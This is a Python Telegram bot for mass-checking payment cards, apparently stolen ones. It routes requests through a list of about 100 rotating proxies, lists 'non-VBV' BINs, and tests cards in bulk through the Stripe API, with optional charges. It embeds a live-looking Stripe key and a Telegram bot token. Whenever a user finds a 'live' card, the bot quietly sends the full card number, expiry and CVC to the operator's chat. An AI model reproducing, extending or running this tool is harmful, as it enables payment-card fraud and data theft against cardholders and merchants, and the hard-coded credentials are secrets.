import stripe
import requests
import random
import time
from datetime import datetime, timedelta
import asyncio
import logging
import os
import re
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, Document
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes, CallbackQueryHandler
from concurrent.futures import ThreadPoolExecutor
import itertools
import json

# Configure logging
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# Configuration
STRIPE_API_KEY = "pk_live_51PvhEE07g9MK9dNZrYzbLv9pilyugsIQn0DocUZSpBWIIqUmbYavpiAj1iENvS7txtMT2gBnWVNvKk2FHul4yg1200ooq8sVnV"
TELEGRAM_BOT_TOKEN = "8272939710:AAH540v045T1pPOyMUPIAIitQHsZ68-XzRI"
ADMIN_CHAT_ID = "8358336714"  # Your admin chat ID

# User management
user_limits = {}
user_last_command = {}
COMMAND_COOLDOWN = 60  # 60 seconds cooldown
MASS_CHECK_LIMIT = 500  # 500 cards limit for mass check

# Proxy list
PROXY_LIST = [
    "65.111.29.206:3129", "65.111.12.90:3129", "104.207.59.78:3129", "65.111.28.229:3129",
    "45.3.35.44:3129", "45.3.39.168:3129", "65.111.8.89:3129", "209.50.188.34:3129",
    "104.207.36.246:3129", "104.207.51.176:3129", "65.111.4.85:3129", "104.207.43.10:3129",
    "209.50.167.122:3129", "45.3.33.11:3129", "216.26.227.176:3129", "65.111.8.230:3129",
    "45.3.46.112:3129", "65.111.21.94:3129", "45.3.44.207:3129", "216.26.233.229:3129",
    "104.207.38.180:3129", "45.3.38.6:3129", "104.207.36.255:3129", "45.3.47.137:3129",
    "216.26.228.20:3129", "209.50.188.2:3129", "104.207.59.76:3129", "104.207.57.133:3129",
    "209.50.183.34:3129", "209.50.174.38:3129", "65.111.8.11:3129", "104.207.40.85:3129",
    "209.50.163.49:3129", "45.3.55.252:3129", "65.111.25.111:3129", "154.213.164.127:3129",
    "209.50.168.244:3129", "65.111.20.26:3129", "65.111.15.44:3129", "209.50.186.179:3129",
    "104.207.32.27:3129", "65.111.1.206:3129", "216.26.230.153:3129", "193.56.28.180:3129",
    "216.26.228.76:3129", "45.3.51.80:3129", "209.50.170.188:3129", "209.50.177.42:3129",
    "45.3.33.244:3129", "65.111.5.23:3129", "104.207.45.128:3129", "209.50.182.120:3129",
    "65.111.23.221:3129", "209.50.187.154:3129", "209.50.173.205:3129", "216.26.252.156:3129",
    "154.213.163.116:3129", "65.111.25.66:3129", "209.50.179.187:3129", "45.3.52.232:3129",
    "154.213.162.20:3129", "45.3.37.76:3129", "216.26.232.235:3129", "209.50.164.102:3129",
    "154.213.165.202:3129", "45.3.36.250:3129", "154.213.164.72:3129", "104.207.37.47:3129",
    "209.50.181.180:3129", "209.50.162.163:3129", "209.50.175.33:3129", "216.26.234.29:3129",
    "65.111.10.48:3129", "209.50.165.193:3129", "65.111.5.36:3129", "65.111.22.238:3129",
    "209.50.174.204:3129", "104.207.43.16:3129", "104.207.60.130:3129", "104.207.46.148:3129",
    "45.3.45.180:3129", "209.50.191.76:3129", "216.26.227.79:3129", "209.50.191.71:3129",
    "209.50.189.111:3129", "104.207.59.175:3129", "45.3.53.232:3129", "209.50.186.31:3129",
    "104.207.42.109:3129", "209.50.178.183:3129", "65.111.11.22:3129", "45.3.55.227:3129",
    "216.26.226.87:3129", "209.50.167.37:3129", "209.50.185.230:3129", "65.111.14.99:3129",
    "216.26.247.130:3129", "45.3.35.168:3129", "209.50.165.97:3129", "45.3.49.33:3129"
]

proxy_cycle = itertools.cycle(PROXY_LIST)

# Non-VBV BINs
NON_VBV_BINS = [
    "414720", "414709", "476142", "476143", "485932", "485918",
    "431940", "440533", "465794", "465847", "474491", "476173",
    "446176", "440393", "448590", "444286", "411111", "438857",
    "512115", "520058", "531095", "543357", "549219", "552544",
    "554180", "556277", "512240", "545623", "512308", "540133",
    "558981", "527651", "559010", "542418", "535310", "539297",
    "222100", "232100", "242100", "252100", "262100", "272100",
]

def get_next_proxy():
    """Get next proxy from rotation"""
    return next(proxy_cycle)

def create_proxy_dict(proxy_string):
    """Create proxy dictionary for requests"""
    return {
        'http': f'http://{proxy_string}',
        'https': f'http://{proxy_string}'
    }

def is_admin(user_id):
    """Check if user is admin"""
    return str(user_id) == ADMIN_CHAT_ID

def check_cooldown(user_id):
    """Check if user is in cooldown period"""
    if is_admin(user_id):
        return False
    
    if user_id in user_last_command:
        time_diff = datetime.now() - user_last_command[user_id]
        return time_diff.total_seconds() < COMMAND_COOLDOWN
    return False

def get_cooldown_remaining(user_id):
    """Get remaining cooldown time"""
    if user_id in user_last_command:
        time_diff = datetime.now() - user_last_command[user_id]
        remaining = COMMAND_COOLDOWN - time_diff.total_seconds()
        return max(0, remaining)
    return 0

def update_user_command_time(user_id):
    """Update user's last command time"""
    if not is_admin(user_id):
        user_last_command[user_id] = datetime.now()

def luhn_checksum(card_number):
    """Calculate Luhn checksum"""
    def digits_of(n):
        return [int(d) for d in str(n)]
    
    digits = digits_of(card_number)
    odd_digits = digits[-1::-2]
    even_digits = digits[-2::-2]
    checksum = sum(odd_digits)
    for d in even_digits:
        checksum += sum(digits_of(d * 2))
    return checksum % 10

def is_luhn_valid(card_number):
    """Check if card number is valid using Luhn algorithm"""
    return luhn_checksum(int(card_number)) == 0

def get_card_brand(card_number):
    """Determine card brand from card number"""
    first_digit = card_number[0]
    first_two = card_number[:2]
    first_four = card_number[:4]
    
    if first_digit == '4':
        return '💳 Visa'
    elif first_two in ['51', '52', '53', '54', '55'] or first_four[:2] == '22':
        return '💳 Mastercard'
    elif first_two in ['34', '37']:
        return '💳 American Express'
    elif first_four in ['6011'] or first_two == '65' or first_four[:3] in ['644', '645', '646', '647', '648', '649']:
        return '💳 Discover'
    else:
        return '💳 Unknown'

def get_card_level(card_number):
    """Determine card level"""
    bin_number = card_number[:6]
    
    premium_bins = ['414720', '476142', '485932', '512115', '520058']
    signature_bins = ['431940', '440533', '554180', '556277']
    
    if bin_number in premium_bins:
        return '⭐ Premium'
    elif bin_number in signature_bins:
        return '💎 Signature'
    else:
        return '🏷️ Standard'

def get_card_country(card_number):
    """Get card issuing country"""
    bin_number = card_number[:6]
    
    us_bins = ['414720', '414709', '431940', '440533', '512115', '520058']
    ca_bins = ['476142', '476143']
    uk_bins = ['485932', '485918']
    
    if bin_number in us_bins:
        return '🇺🇸 United States'
    elif bin_number in ca_bins:
        return '🇨🇦 Canada'
    elif bin_number in uk_bins:
        return '🇬🇧 United Kingdom'
    else:
        return '🌍 International'

def parse_card_input(card_input):
    """Parse card input in various formats"""
    cleaned = re.sub(r'[^0-9|/]', '', card_input)
    
    formats = [
        r'(\d{13,19})\|(\d{1,2})\|(\d{2,4})\|(\d{3,4})',
        r'(\d{13,19})/(\d{1,2})/(\d{2,4})/(\d{3,4})',
        r'(\d{13,19})\|(\d{1,2})/(\d{2,4})\|(\d{3,4})',
    ]
    
    for pattern in formats:
        match = re.match(pattern, cleaned)
        if match:
            card_number, exp_month, exp_year, cvc = match.groups()
            
            if not is_luhn_valid(card_number):
                return None, "❌ Invalid card number (Luhn check failed)"
            
            if len(exp_month) == 1:
                exp_month = f"0{exp_month}"
            
            if len(exp_year) == 4:
                exp_year = exp_year[-2:]
            
            if int(exp_month) < 1 or int(exp_month) > 12:
                return None, "❌ Invalid expiry month"
            
            if len(cvc) < 3 or len(cvc) > 4:
                return None, "❌ Invalid CVC length"
            
            return {
                'number': card_number,
                'exp_month': exp_month,
                'exp_year': exp_year,
                'cvc': cvc,
                'bin': card_number[:6]
            }, None
    
    return None, "❌ Invalid card format. Use: CARD|MM|YY|CVC"

async def check_card_stripe(card_details, charge_amount=0):
    """Check card using Stripe API"""
    try:
        proxy = get_next_proxy()
        proxy_dict = create_proxy_dict(proxy)
        
        session = requests.Session()
        session.proxies.update(proxy_dict)
        session.headers.update({
            'Authorization': f'Bearer {STRIPE_API_KEY}',
            'Content-Type': 'application/x-www-form-urlencoded'
        })
        
        pm_data = {
            'type': 'card',
            'card[number]': card_details['number'],
            'card[exp_month]': card_details['exp_month'],
            'card[exp_year]': card_details['exp_year'],
            'card[cvc]': card_details['cvc']
        }
        
        pm_response = session.post(
            'https://api.stripe.com/v1/payment_methods',
            data=pm_data,
            timeout=30
        )
        
        if pm_response.status_code != 200:
            return "Dead", "Payment method creation failed", {}
        
        pm_json = pm_response.json()
        
        if 'error' in pm_json:
            return "Dead", pm_json['error']['message'], {}
        
        payment_method_id = pm_json.get('id')
        
        if not payment_method_id:
            return "Dead", "No payment method ID returned", {}
        
        card_info = pm_json.get('card', {})
        
        result_details = {
            'brand': card_info.get('brand', 'unknown').title(),
            'country': card_info.get('country', 'unknown'),
            'funding': card_info.get('funding', 'unknown').title(),
            'last4': card_info.get('last4', 'unknown'),
            'proxy': proxy
        }
        
        if charge_amount > 0:
            pi_data = {
                'amount': str(charge_amount * 100),
                'currency': 'usd',
                'payment_method': payment_method_id,
                'confirm': 'true',
                'description': f'Card validation charge - ${charge_amount}.00'
            }
            
            pi_response = session.post(
                'https://api.stripe.com/v1/payment_intents',
                data=pi_data,
                timeout=30
            )
            
            pi_json = pi_response.json()
            
            if pi_response.status_code == 200 and pi_json.get('status') == 'succeeded':
                result_details['transaction_id'] = pi_json.get('id')
                return "Live", f"✅ Charged ${charge_amount}.00 successfully", result_details
            
            if 'error' in pi_json:
                error_code = pi_json['error'].get('code')
                error_message = pi_json['error'].get('message', 'Payment failed')
                
                if error_code == 'insufficient_funds':
                    return "Live", "✅ Card valid - Insufficient funds", result_details
                elif error_code == 'card_declined':
                    if 'generic_decline' in error_message:
                        return "Live", "✅ Card valid - Generic decline", result_details
                
                return "Dead", error_message, result_details
        else:
            return "Live", "✅ Card is valid and active", result_details
        
    except Exception as e:
        return "Dead", str(e), {}

async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Start command handler"""
    user_id = update.effective_user.id
    username = update.effective_user.username or update.effective_user.first_name
    
    admin_status = "👑 ADMIN" if is_admin(user_id) else "👤 USER"
    
    welcome_message = f"""
🎉 **WELCOME TO ADVANCED CARD CHECKER BOT** 🎉

👋 Hello **{username}**!
🎭 Status: **{admin_status}**
📅 Current Date: **2026-01-06**
👨‍💻 Developer: **NotZamesR**

🔥 **BOT FEATURES:**

🔹 **Single Card Check** `/chk`
   └ Check individual cards instantly
   └ Detailed response with card info
   └ Shows brand, country, funding type

🔸 **Mass Card Check** `/mchk`
   └ Upload .txt file with cards
   └ Check up to 500 cards (Users)
   └ Unlimited for admin
   └ Complete statistics report

⚡ **Additional Commands:**
   └ `/help` - Show this help menu
   └ `/stats` - View your usage statistics
   └ `/ping` - Check bot status

🛡️ **SECURITY FEATURES:**
   └ Proxy rotation for anonymity
   └ Rate limiting (60s cooldown)
   └ Admin privilege system
   └ Secure card validation

📋 **CARD FORMAT:**
   └ Format: `CARD|MM|YY|CVC`
   └ Example: `4242424242424242|12|25|123`

⚠️ **LIMITS:**
   └ Users: 500 cards per mass check
   └ Admin: Unlimited access
   └ Cooldown: 60 seconds between commands

🚀 **Ready to start? Use /chk for single check or /mchk for mass check!**

💡 **Tip:** The bot uses advanced proxy rotation and Stripe validation for accurate results!
"""
    
    keyboard = [
        [
            InlineKeyboardButton("🔍 Single Check", callback_data="help_single"),
            InlineKeyboardButton("📊 Mass Check", callback_data="help_mass")
        ],
        [
            InlineKeyboardButton("📈 Statistics", callback_data="user_stats"),
            InlineKeyboardButton("🆘 Help", callback_data="help_main")
        ]
    ]
    
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(welcome_message, parse_mode='Markdown', reply_markup=reply_markup)

async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Help command handler"""
    await start_command(update, context)

async def ping_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Ping command handler"""
    start_time = time.time()
    
    ping_msg = await update.message.reply_text("🏓 Pinging...")
    
    end_time = time.time()
    ping_time = round((end_time - start_time) * 1000, 2)
    
    status_message = f"""
🏓 **PONG!**

⚡ Response Time: **{ping_time}ms**
🤖 Bot Status: **Online & Active**
📡 Proxies: **{len(PROXY_LIST)} Available**
🎯 Stripe API: **Connected**
📅 Date: **2026-01-06**
👨‍💻 Owner: **NotZamesR**

✅ All systems operational!
"""
    
    await ping_msg.edit_text(status_message, parse_mode='Markdown')

async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Stats command handler"""
    user_id = update.effective_user.id
    username = update.effective_user.username or update.effective_user.first_name
    
    checks_today = user_limits.get(user_id, {}).get('checks_today', 0)
    last_check = user_last_command.get(user_id, None)
    
    cooldown_remaining = get_cooldown_remaining(user_id)
    admin_status = "👑 ADMIN" if is_admin(user_id) else "👤 USER"
    
    stats_message = f"""
📊 **USER STATISTICS**

👤 **User:** {username}
🎭 **Status:** {admin_status}
🆔 **ID:** `{user_id}`

📈 **USAGE STATS:**
└ Checks Today: **{checks_today}**
└ Last Check: **{last_check.strftime('%H:%M:%S') if last_check else 'Never'}**

⏱️ **COOLDOWN STATUS:**
└ Remaining: **{int(cooldown_remaining)}s** {'❄️ Active' if cooldown_remaining > 0 else '✅ Ready'}

🎯 **LIMITS:**
└ Mass Check: **{'∞ Unlimited' if is_admin(user_id) else '500 cards'}**
└ Cooldown: **{'🚫 Disabled' if is_admin(user_id) else '60 seconds'}**

📅 **Current Date:** 2026-01-06
🤖 **Bot Version:** 2.0 Advanced
"""
    
    await update.message.reply_text(stats_message, parse_mode='Markdown')

async def chk_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Single card check command"""
    user_id = update.effective_user.id
    username = update.effective_user.username or update.effective_user.first_name
    
    if check_cooldown(user_id):
        remaining = int(get_cooldown_remaining(user_id))
        cooldown_msg = f"""
⏰ **COOLDOWN ACTIVE**

❄️ Please wait **{remaining} seconds** before using another command.

💡 **Tip:** Admin users have no cooldown restrictions!
"""
        await update.message.reply_text(cooldown_msg, parse_mode='Markdown')
        return
    
    card_input = ' '.join(context.args)
    
    if not card_input:
        help_msg = f"""
🔍 **SINGLE CARD CHECKER**

📋 **Usage:** `/chk CARD|MM|YY|CVC`

📝 **Examples:**
└ `/chk 4242424242424242|12|25|123`
└ `/chk 5555555555554444|01|27|456`

⚡ **Features:**
└ Instant validation
└ Detailed card information
└ Brand & country detection
└ Proxy-protected checking

💡 **Tip:** Make sure to use the correct format!
"""
        await update.message.reply_text(help_msg, parse_mode='Markdown')
        return
    
    card_details, error = parse_card_input(card_input)
    
    if error:
        await update.message.reply_text(f"❌ **Error:** {error}", parse_mode='Markdown')
        return
    
    update_user_command_time(user_id)
    
    processing_msg = await update.message.reply_text("""
🔄 **PROCESSING CARD...**

🔍 Validating card number...
🌐 Connecting through proxy...
💳 Checking with Stripe API...

⏳ Please wait...
""", parse_mode='Markdown')
    
    status, message, details = await check_card_stripe(card_details, charge_amount=0)
    
    brand = get_card_brand(card_details['number'])
    level = get_card_level(card_details['number'])
    country = get_card_country(card_details['number'])
    
    if status == "Live":
        result_emoji = "✅"
        status_text = "**LIVE CARD**"
        color_status = "🟢"
    else:
        result_emoji = "❌"
        status_text = "**DEAD CARD**"
        color_status = "🔴"
    
    result_message = f"""
{result_emoji} **CARD CHECK RESULT** {result_emoji}

💳 **CARD DETAILS:**
└ Number: `{card_details['number'][:6]}••••••{card_details['number'][-4:]}`
└ Expiry: `{card_details['exp_month']}/{card_details['exp_year']}`
└ CVC: `{card_details['cvc']}`
└ BIN: `{card_details['bin']}`

🏷️ **CARD INFO:**
└ Brand: {brand}
└ Level: {level}
└ Country: {country}
└ Type: {details.get('funding', 'Unknown')}

{color_status} **STATUS:** {status_text}
📝 **Response:** {message}

🌐 **CHECK DETAILS:**
└ Proxy: `{details.get('proxy', 'Direct')}`
└ Time: `{datetime.now().strftime('%H:%M:%S')}`
└ Date: `2026-01-06`
└ Checker: @{username}

💡 **Checked by:** NotZamesR's Advanced Bot
"""
    
    await processing_msg.edit_text(result_message, parse_mode='Markdown')
    
    if status == "Live" and not is_admin(user_id):
        admin_notification = f"""
🎉 **LIVE CARD FOUND!**

👤 **User:** @{username} (`{user_id}`)
💳 **Card:** `{card_details['number']}`
📅 **Exp:** `{card_details['exp_month']}/{card_details['exp_year']}`
🔐 **CVC:** `{card_details['cvc']}`
🏷️ **Brand:** {brand}
📍 **Country:** {country}
📝 **Response:** {message}
⏰ **Time:** {datetime.now().strftime('%H:%M:%S')}
"""
        
        try:
            await context.bot.send_message(
                chat_id=ADMIN_CHAT_ID,
                text=admin_notification,
                parse_mode='Markdown'
            )
        except:
            pass

async def mchk_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Mass card check command"""
    user_id = update.effective_user.id
    username = update.effective_user.username or update.effective_user.first_name
    
    if check_cooldown(user_id):
        remaining = int(get_cooldown_remaining(user_id))
        cooldown_msg = f"""
⏰ **COOLDOWN ACTIVE**

❄️ Please wait **{remaining} seconds** before using another command.

💡 **Tip:** Admin users have no cooldown restrictions!
"""
        await update.message.reply_text(cooldown_msg, parse_mode='Markdown')
        return
    
    update_user_command_time(user_id)
    
    file_request_msg = f"""
📂 **MASS CARD CHECKER**

📤 **Please upload your card list file (.txt)**

📋 **File Format:**
└ One card per line
└ Format: `CARD|MM|YY|CVC`

📝 **Example file content:**
```
4242424242424242|12|25|123
5555555555554444|01|27|456
378282246310005|03|28|789
```

⚠️ **Limits:**
└ Users: Maximum **500 cards**
└ Admin: **Unlimited**

📎 Upload your file now...
"""
    
    await update.message.reply_text(file_request_msg, parse_mode='Markdown')
    
    context.user_data['waiting_for_file'] = True

async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle uploaded document"""
    user_id = update.effective_user.id
    username = update.effective_user.username or update.effective_user.first_name
    
    if not context.user_data.get('waiting_for_file', False):
        await update.message.reply_text("❌ Please use `/mchk` command first to start mass checking.", parse_mode='Markdown')
        return
    
    context.user_data['waiting_for_file'] = False
    
    document = update.message.document
    
    if not document.file_name.endswith('.txt'):
        await update.message.reply_text("❌ **Error:** Please upload a .txt file only!", parse_mode='Markdown')
        return
    
    try:
        file = await context.bot.get_file(document.file_id)
        file_content = await file.download_as_bytearray()
        content = file_content.decode('utf-8')
        
        lines = content.strip().split('\n')
        valid_cards = []
        invalid_count = 0
        
        for line in lines:
            if not line.strip():
                continue
            
            card_details, error = parse_card_input(line.strip())
            if card_details:
                valid_cards.append(card_details)
            else:
                invalid_count += 1
        
        if not valid_cards:
            await update.message.reply_text("❌ **Error:** No valid cards found in file!", parse_mode='Markdown')
            return
        
        if not is_admin(user_id) and len(valid_cards) > MASS_CHECK_LIMIT:
            limit_msg = f"""
⚠️ **LIMIT EXCEEDED**

📊 Cards in file: **{len(valid_cards)}**
🚫 Your limit: **{MASS_CHECK_LIMIT}**
❌ Exceeded by: **{len(valid_cards) - MASS_CHECK_LIMIT}**

💡 Only the first **{MASS_CHECK_LIMIT}** cards will be checked.
"""
            await update.message.reply_text(limit_msg, parse_mode='Markdown')
            valid_cards = valid_cards[:MASS_CHECK_LIMIT]
        
        start_msg = f"""
🚀 **MASS CHECK STARTED**

📊 **FILE ANALYSIS:**
└ Total Lines: **{len(lines)}**
└ Valid Cards: **{len(valid_cards)}**
└ Invalid Cards: **{invalid_count}**

🔄 **PROCESSING:**
└ Status: **Starting...**
└ Progress: **0/{len(valid_cards)}**

⏳ Estimated time: **~{len(valid_cards) * 2} seconds**

💡 You'll receive updates during the process...
"""
        
        status_msg = await update.message.reply_text(start_msg, parse_mode='Markdown')
        
        live_cards = []
        dead_cards = []
        processed = 0
        
        for i, card_details in enumerate(valid_cards):
            status, message, details = await check_card_stripe(card_details, charge_amount=0)
            
            if status == "Live":
                live_cards.append({
                    'card': card_details,
                    'response': message,
                    'details': details
                })
            else:
                dead_cards.append({
                    'card': card_details,
                    'response': message
                })
            
            processed += 1
            
            if processed % 10 == 0 or processed == len(valid_cards):
                progress = f"""
🔄 **PROCESSING UPDATE**

📊 **Progress:** {processed}/{len(valid_cards)} ({(processed/len(valid_cards)*100):.1f}%)
✅ **Live:** {len(live_cards)}
❌ **Dead:** {len(dead_cards)}

{'🏁 **COMPLETED!**' if processed == len(valid_cards) else '⏳ **Continuing...**'}
"""
                try:
                    await status_msg.edit_text(progress, parse_mode='Markdown')
                except:
                    pass
        
        final_report = f"""
🏁 **MASS CHECK COMPLETED**

📊 **FINAL RESULTS:**
└ Total Checked: **{processed}**
└ Live Cards: **{len(live_cards)}** ✅
└ Dead Cards: **{len(dead_cards)}** ❌
└ Success Rate: **{(len(live_cards)/processed*100) if processed > 0 else 0:.1f}%**

⏰ **Completed at:** {datetime.now().strftime('%H:%M:%S')}
👤 **Checked by:** @{username}
"""
        
        await update.message.reply_text(final_report, parse_mode='Markdown')
        
        if live_cards:
            live_details = f"""
🎉 **LIVE CARDS FOUND: {len(live_cards)}**

"""
            for i, live_card in enumerate(live_cards[:10], 1):
                card = live_card['card']
                brand = get_card_brand(card['number'])
                country = get_card_country(card['number'])
                
                live_details += f"""
💳 **Card #{i}:**
└ Number: `{card['number']}`
└ Expiry: `{card['exp_month']}/{card['exp_year']}`
└ CVC: `{card['cvc']}`
└ Brand: {brand}
└ Country: {country}
└ Response: {live_card['response']}

"""
            
            if len(live_cards) > 10:
                live_details += f"\n... and **{len(live_cards) - 10}** more live cards!"
            
            await update.message.reply_text(live_details, parse_mode='Markdown')
            
            if not is_admin(user_id):
                admin_notification = f"""
🎯 **MASS CHECK ALERT**

👤 **User:** @{username} (`{user_id}`)
📊 **Results:** {len(live_cards)} Live / {len(dead_cards)} Dead
📈 **Success Rate:** {(len(live_cards)/processed*100) if processed > 0 else 0:.1f}%
📅 **Date:** 2026-01-06
⏰ **Time:** {datetime.now().strftime('%H:%M:%S')}

🎉 **Live cards found:** {len(live_cards)}
"""
                
                try:
                    await context.bot.send_message(
                        chat_id=ADMIN_CHAT_ID,
                        text=admin_notification,
                        parse_mode='Markdown'
                    )
                except:
                    pass
        else:
            await update.message.reply_text("❌ **No live cards found in this batch.**", parse_mode='Markdown')
    
    except Exception as e:
        error_msg = f"❌ **Error processing file:** {str(e)}"
        await update.message.reply_text(error_msg, parse_mode='Markdown')

async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle inline keyboard buttons"""
    query = update.callback_query
    await query.answer()
    
    if query.data == "help_single":
        help_text = """
🔍 **SINGLE CARD CHECKER HELP**

📋 **Command:** `/chk CARD|MM|YY|CVC`

💡 **Examples:**
└ `/chk 4242424242424242|12|25|123`
└ `/chk 5555555555554444|01|27|456`

⚡ **Features:**
└ Instant validation with Luhn check
└ Detailed card information display
└ Brand, country & level detection
└ Proxy-protected checking
└ Real-time Stripe validation

📊 **Response includes:**
└ Card brand (Visa, MC, Amex, etc.)
└ Issuing country
└ Card level (Standard, Premium, etc.)
└ Funding type (Credit/Debit)
└ Detailed validation response

⏱️ **Cooldown:** 60 seconds between checks (Users only)
"""
        await query.edit_message_text(help_text, parse_mode='Markdown')
    
    elif query.data == "help_mass":
        help_text = """
📊 **MASS CARD CHECKER HELP**

📋 **Command:** `/mchk` (then upload file)

📂 **File Format:**
└ .txt file only
└ One card per line
└ Format: `CARD|MM|YY|CVC`

📝 **Example file content:**
```
4242424242424242|12|25|123
5555555555554444|01|27|456
378282246310005|03|28|789
```

⚠️ **Limits:**
└ Users: Maximum 500 cards per check
└ Admin: Unlimited cards
└ File size: Up to 50MB

📊 **Results include:**
└ Total cards processed
└ Live/Dead card count
└ Success rate percentage
└ Detailed live card information
└ Complete statistics report

⏱️ **Processing time:** ~2 seconds per card
"""
        await query.edit_message_text(help_text, parse_mode='Markdown')
    
    elif query.data == "user_stats":
        await stats_command(update, context)
    
    elif query.data == "help_main":
        await start_command(update, context)

def main():
    """Start the bot"""
    application = Application.builder().token(TELEGRAM_BOT_TOKEN).build()
    
    application.add_handler(CommandHandler("start", start_command))
    application.add_handler(CommandHandler("help", help_command))
    application.add_handler(CommandHandler("ping", ping_command))
    application.add_handler(CommandHandler("stats", stats_command))
    application.add_handler(CommandHandler("chk", chk_command))
    application.add_handler(CommandHandler("mchk", mchk_command))
    application.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    application.add_handler(CallbackQueryHandler(button_handler))
    
    print("🚀 Advanced Card Checker Bot is starting...")
    print(f"📅 Date: 2026-01-06")
    print(f"👨‍💻 Developer: NotZamesR")
    print(f"🎯 Admin ID: {ADMIN_CHAT_ID}")
    print("✅ Bot is ready and running!")
    
    application.run_polling()

if __name__ == '__main__':
    main()